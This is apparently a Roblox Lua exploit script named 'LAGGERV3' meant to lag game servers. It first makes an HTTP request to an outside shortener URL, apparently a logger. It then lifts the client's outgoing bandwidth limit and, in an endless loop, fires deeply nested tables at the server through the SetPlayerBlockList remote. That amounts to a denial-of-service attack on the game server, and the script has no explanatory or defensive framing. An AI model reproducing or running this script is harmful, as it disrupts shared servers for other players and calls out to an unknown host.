
game:HttpGet('https://ezstat.ru/2AVV07')
game.StarterGui:SetCore('SendNotification', {
    Title = 'LAGGERV3',
    Text = 'lag started',
})
coroutine.resume(coroutine.create(function()
    game.Players.PlayerRemoving:Connect(function(p1)
        print('A player has left: ' .. p1.Name)
        game.StarterGui:SetCore('SendNotification', {
            Title = 'LAGGERV3',
            Text = p1.Name .. ' has left!',
        })
    end)
    game.Players.PlayerAdded:Connect(function(p2)
        print('A player has entered: ' .. p2.Name)
        game.StarterGui:SetCore('SendNotification', {
            Title = 'LAGGERV3',
            Text = p2.Name .. ' has joined the game!',
        })
    end)
end))

while wait(0.6) do
    game:GetService('NetworkClient'):SetOutgoingKBPSLimit(math.huge)

    local function u5(p3)
        local v4 = 499999

        if type(p3) == 'number' then
            return v4 / (p3 + 2)
        else
            return nil
        end
    end

    (function(p6, p7)
        local v8 = {}

        table.insert(v8, {})

        z = v8[1]

        local v9 = {}

        for _ = 1, p6 do
            local v10 = {}

            table.insert(z, v10)

            z = v10
        end
        for _ = 1, u5(p6) or 999999 do
            table.insert(v9, v8)
        end
        for _ = 1, p7 do
            game.RobloxReplicatedStorage.SetPlayerBlockList:FireServer(v9)
        end
    end)(150, 1)
end
